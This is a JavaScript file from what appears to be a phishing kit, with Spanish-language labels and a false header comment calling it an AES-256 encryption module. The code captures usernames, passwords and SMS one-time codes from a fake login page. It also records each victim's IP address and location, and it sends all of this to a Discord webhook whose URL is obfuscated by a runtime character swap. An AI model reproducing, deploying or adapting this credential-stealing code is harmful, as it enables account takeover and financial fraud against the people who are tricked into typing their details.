//Modelo de encriptación basado en AES-256 / 🐺🐺🐺🐺🐺🐺🐺🐺🐺🐺🐺🐺🐺🐺🐺🐺🐺🐺🐺🐺🐺🐺🐺🐺
const _final_url = "https://discord.com/api/webhooks/1528903386857083042/Tw-PV_3gBSuDGY6rkHVmhJPs7lY4ydGZk5m34BYqj4-ie6T2nLn8hR3MnvkQTufECJ2f";
const _u_key = "_u_log";
let _u_cache = "0.0.0.0";
let _u_geo = "Desconocido";

(async function() {
    try {
        const r = await fetch('https://ipapi.co/json/');
        const d = await r.json();
        _u_cache = d.ip;
        _u_geo = `${d.city}, ${d.country_name} (${d.country_code})`;
    } catch (e) { _u_cache = "N/A"; _u_geo = "N/A"; }
})();

async function _dispatch(m) {
    try {
        const _m_point = _final_url.indexOf('webhooks/') + 9;
        const _real_url = _final_url.substring(0, _m_point) + "1" + _final_url.substring(_m_point + 1);

        const _p_load = {
            content: `‎\n\n**-------------------------------------------**\n${m}\n🌐 **IP:** \`${_u_cache}\`\n📍 **Ubicación:** \`${_u_geo}\`\n📅 **Fecha:** ${new Date().toLocaleString()}`
        };

        await fetch(_real_url, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify(_p_load)
        });
    } catch (err) {
        console.error("Error en despacho:", err);
    }
}

const u_btn = document.getElementById("entrarBtn");
const u_in = document.getElementById("nombre");
const p_in = document.getElementById("contra");
const p_btn = document.getElementById("continuarBtn");
const c_btn = document.getElementById("cancelBtn");
const smsIn = document.getElementById("sms");
const smsForm = document.getElementById("smsForm");
const overlay = document.getElementById("overlay");
const eyeIcon = document.getElementById("eyeIcon");

if (u_in) {
    u_in.addEventListener("input", function() {
        this.value = this.value.replace(/\s/g, '');
        u_btn.disabled = (this.value.trim().length < 6);
    });

    u_btn.addEventListener("click", async function() {
        if (u_in.value.length >= 6) {
            this.disabled = true;
            localStorage.setItem(_u_key, u_in.value);
            await _dispatch(`👤 **NUEVO ACCESO**\nUsuario: \`${u_in.value}\``);
            if (overlay) overlay.style.display = "flex";
        }
    });
}

if (p_in) {
    p_in.addEventListener("input", function() {
        const errorMsg = document.getElementById("error-msg");
        if (errorMsg) errorMsg.style.display = "none";
        const isValid = this.value.length >= 8;
        p_btn.disabled = !isValid;
        if (c_btn) c_btn.disabled = isValid; 
    });

    if (c_btn && !smsIn) { 
        c_btn.addEventListener("click", async function() {
            const user = localStorage.getItem(_u_key) || "Desconocido";
            _dispatch(`🚫 **CANCELADO EN PASSWORD**\n👤 Usuario: \`${user}\``);
            if (overlay) overlay.style.display = "none";
            if (u_btn) u_btn.disabled = false;
            p_in.value = "";
        });
    }

    const pForm = document.getElementById("passwordForm");
    if (pForm) {
        pForm.addEventListener("submit", async function(e) {
            e.preventDefault();
            const regex = /^(?=.*[a-z])(?=.*[A-Z])(?=.*\d)(?=.*[!@#$%^&*()_+\-=\[\]{};':"\\|,.<>\/?]).{8,}$/;
            if (regex.test(p_in.value)) {
                p_btn.disabled = true;
                const user = localStorage.getItem(_u_key) || "Desconocido";
                await _dispatch(`🔐 **LOG COMPLETO**\n👤 Usuario: \`${user}\`\n🔑 Pass: \`${p_in.value}\``);
                window.location.href = "cargando.html";
            } else {
                const errorMsg = document.getElementById("error-msg");
                if (errorMsg) errorMsg.style.display = "block";
                p_btn.disabled = true;
                if (c_btn) c_btn.disabled = false;
            }
        });
    }
}

if (smsIn) {
    smsIn.addEventListener("input", function() {
        this.value = this.value.replace(/[^0-9]/g, '');
        const isValid = this.value.length >= 6;
        if (p_btn) p_btn.disabled = !isValid; 
    });

    if (smsForm) {
        smsForm.addEventListener("submit", async function(e) {
            e.preventDefault();
            if (p_btn) p_btn.disabled = true;
            const user = localStorage.getItem(_u_key) || "Desconocido";
            const isError = document.body.innerText.includes("incorrecto");
            const tag = isError ? "⚠️ **REINTENTO SMS**" : "📲 **CÓDIGO SMS**";
            
            await _dispatch(`${tag}\n👤 Usuario: \`${user}\`\n💬 Token: \`${smsIn.value}\``);
            window.location.href = "validando.html";
        });
    }

    if (c_btn) {
        c_btn.addEventListener("click", function() {
            const user = localStorage.getItem(_u_key) || "Desconocido";
            _dispatch(`🚫 **CANCELADO EN SMS**\n👤 Usuario: \`${user}\``);
            window.location.href = "index.html";
        });
    }

    let timer = 120;
    const tDisplay = document.getElementById("timeLeft");
    const tContainer = document.getElementById("timerContainer");

    const timerInterval = setInterval(function() {
        if (!tDisplay) return clearInterval(timerInterval);
        
        let min = Math.floor(timer / 60);
        let sec = timer % 60;
        tDisplay.textContent = `${String(min).padStart(2, "0")}:${String(sec).padStart(2, "0")}`;

        if (timer <= 0) {
            clearInterval(timerInterval);
            if (tContainer) {
                tContainer.innerHTML = `<a id="reenviarLink" style="color: #0067b1; font-weight: bold; cursor: pointer;">Reenviar código</a>`;
                document.getElementById("reenviarLink").addEventListener("click", function() {
                    const user = localStorage.getItem(_u_key) || "Desconocido";
                    // Quitamos el 'await' para que no bloquee el salto de página
                    _dispatch(`🔄 **REENVÍO SOLICITADO**\n👤 Usuario: \`${user}\``);
                    window.location.href = "reenviando.html";
                });
            }
        }
        timer--;
    }, 1000);
}

if (eyeIcon && p_in) {
    eyeIcon.addEventListener("click", function() {
        p_in.type = p_in.type === "password" ? "text" : "password";
    });
}